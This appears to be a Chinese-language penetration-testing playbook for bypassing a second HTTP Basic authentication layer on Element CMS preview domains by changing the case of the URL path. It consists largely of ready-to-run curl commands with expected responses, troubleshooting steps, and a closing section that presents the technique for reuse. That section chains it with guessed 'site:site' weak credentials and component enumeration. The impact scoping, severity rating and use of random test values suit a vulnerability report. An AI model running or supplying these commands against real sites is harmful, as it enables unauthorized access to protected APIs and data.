# Element CMS qa 预览域 /element-api/component/ 第二套 HTTP Basic 可被路径大小写变体绕过

## 0. 漏洞模型（两层并列的门）

Element CMS 的预览域（qa./staging./preview.）前面通常有：

```
客户端 → CloudFront(边缘, 按 Host 路由) → nginx 1.24.0 (x-powered-by: Express)
                                            ├─ 站点级 Basic  realm="Restricted"        （覆盖 /、/?draft=true 等）
                                            └─ 前缀级 Basic  realm="Authorization Required" （仅覆盖 /element-api/component/）
                                                 ↓
                                          Element API component handler
                                          （x-powered-by: Element, x-element-pm2-id: <name>-0）
```

- 前缀级那套 Basic 用的是**另一组**凭据：站点级弱凭据（站点名:站点名）在这里恒 401 / 12B。
- 该前缀的匹配**大小写敏感**：`/ELEMENT-API/component/…` 或 `/element-api/COMPONENT/…`
  不命中这个 location，于是请求越过第二门，直接落到 Element API handler。
- 绕过只跳过第二门；站点级 Basic 仍是入口（无 Authorization 时任何大小写都 401）。

## 1. 前置

- 预览域解析在 CloudFront 后：必须 `--resolve <host>:443:<CF_IP>`，保留 SNI/Host；
- 必须 `--noproxy '*'`（本机代理会把流量拉回 Cloudflare，拿到 403 + cf-ray）；
- curl 加 `--path-as-is`（保留原始路径大小写，避免代理/客户端归一化）；
- 已获得站点级弱凭据（`<site>:<site>`，可由站点注册名派生）。

## 2. 基线：小写前缀 = 被第二套 Basic 拦

```bash
curl -sk -D - --noproxy '*' --path-as-is \
  --resolve qa.<domain>:443:<CF_IP> \
  -u '<site>:<site>' \
  'https://qa.<domain>/element-api/component/auto-insurance-funnel/?draft=true'
```

期望：

```http
HTTP/2 401
www-authenticate: Basic realm="Authorization Required"
content-length: 12
server: nginx/1.24.0
x-powered-by: Express
```

关键判据：**realm 与站点门不同**（站点门是 `realm="Restricted"`），说明这是并列的第二套凭据，
不是站点级口令输错。

## 3. 绕过：只改前缀大小写

```bash
curl -sk -D - --noproxy '*' --path-as-is \
  --resolve qa.<domain>:443:<CF_IP> \
  -u '<site>:<site>' \
  'https://qa.<domain>/ELEMENT-API/component/auto-insurance-funnel/?draft=true'
```

```http
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 46
x-powered-by: Element
x-element-pm2-id: qaelement00-0
```

```json
{"status":false,"error_msg":"Invalid Zipcode"}
```

两个变体都要试，不同部署只对其中一段敏感：

```
/ELEMENT-API/component/…     ← 第一段大写
/element-api/COMPONENT/…     ← 第二段大写
```

## 4. 证明 handler 真实执行（不是静态软页）

```bash
# 第一次：只有 zip
curl -sk --noproxy '*' --path-as-is --resolve qa.<domain>:443:<CF_IP> -u '<site>:<site>' \
  'https://qa.<domain>/ELEMENT-API/component/auto-insurance-funnel/?draft=true&zip=10001'
# → 200 / 52B  {"status":false,"error_msg":"\"pcuid\" is required"}

# 第二次：补 pcuid（随机值，不要用真实用户数据）
curl -sk --noproxy '*' --path-as-is --resolve qa.<domain>:443:<CF_IP> -u '<site>:<site>' \
  'https://qa.<domain>/ELEMENT-API/component/auto-insurance-funnel/?draft=true&zip=10001&pcuid=zzqtest123'
# → 200 / 4365B
# {"status":true,"data":{"items":[ {"name":"…","affiliate_link":"https://<domain>/go/<ptoken>?…&zip=10001"}, … ],
#   "city":{"city":"New York City","state":"New York"},"req":{"zip":"10001"}}}
```

判据：参数校验**分段出现**（先报 zip、再报 pcuid）+ 返回含城市/请求回显的真实业务 JSON。

## 5. 第二门独立性对照（必做）

```bash
# a) 大写路径但不带 Authorization → 站点门仍在
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' --path-as-is \
  --resolve qa.<domain>:443:<CF_IP> \
  'https://qa.<domain>/ELEMENT-API/component/auto-insurance-funnel/?draft=true'
# 期望 401 12

# b) 站点级路径带凭据 → 站点门正常放行
curl -sk -D - -o /dev/null --noproxy '*' --resolve qa.<domain>:443:<CF_IP> \
  -u '<site>:<site>' 'https://qa.<domain>/'
# 期望 301 Location: /?draft=true；跟随得 200 / 数百 KB
```

结论：两眼门并列、互不替代；绕过只是跳过了更严的那一层。

## 6. 影响面界定（决定定级，必做）

同一个 handler 在生产边缘往往**本就匿名可读**：

```bash
curl -sk -D - --noproxy '*' --resolve <domain>:443:<CF_IP> \
  'https://<domain>/element-api/component/auto-insurance-funnel/?draft=true&zip=10001&pcuid=zzqtest123'
# → 200 / 4325B, x-element-pm2-id: element01-10, 同样 N 家保险商数据
```

因此：

- 若 prod 匿名同样 200 且数据一致 ⇒ 本条 = **鉴权控制失效 / 多挂了一道无效门**，
  数据面没有新增，定级 **low**；
- 不要写成"内部保险商数据泄露"或"生产数据被绕过读取"。

## 7. 失败排查

| 现象 | 原因 / 处置 |
|---|---|
| 403 + `cf-ray` | 还在 Cloudflare 通道：`--resolve` 没生效或 `https_proxy` 未被 `--noproxy '*'` 覆盖 |
| 大小写变体仍 401/12B | 该部署前缀匹配不区分大小写，或第二门挂在全局中间件上 → 本绕过不成立；用 realm 值判断拦你的是哪套门 |
| 200 但 body 是通用 SPA / JSON 错误壳，无 `x-element-pm2-id` | component 名不对，需枚举 `/element-api/component/<name>/` |
| 404 且 body 与随机不存在路径逐字节一致 | 打到软页，换组件名或换 `/element-api/` 下其他命名空间 |
| 大写路径却 404 | 路径被 shell 通配或代理归一化：确认已加 `--path-as-is` 且 URL 整体被引号包裹 |
| 站点级凭据在 `/element-api/…` 恒 401 就以为"没权限" | 这正是第二套门的表现，先做大写变形再下结论 |

## 8. 复用价值

- 后台/内部 API 面侦察时，`/element-api/component/<name>/` 是一个不走站点地图的组件清单入口，
  可据此枚举 Element API 的业务组件（漏斗、报价、推荐位等）。
- 同一产品的预览域常见"站点门 realm=Restricted + 前缀门 realm=Authorization Required"双层结构，
  看到两套 realm 就应立刻做路径大小写/编码变体矩阵。
- 与"站点名:站点名 弱凭据"那条配合使用：弱凭据开门 → 本条绕过第二门 → 摸组件清单。
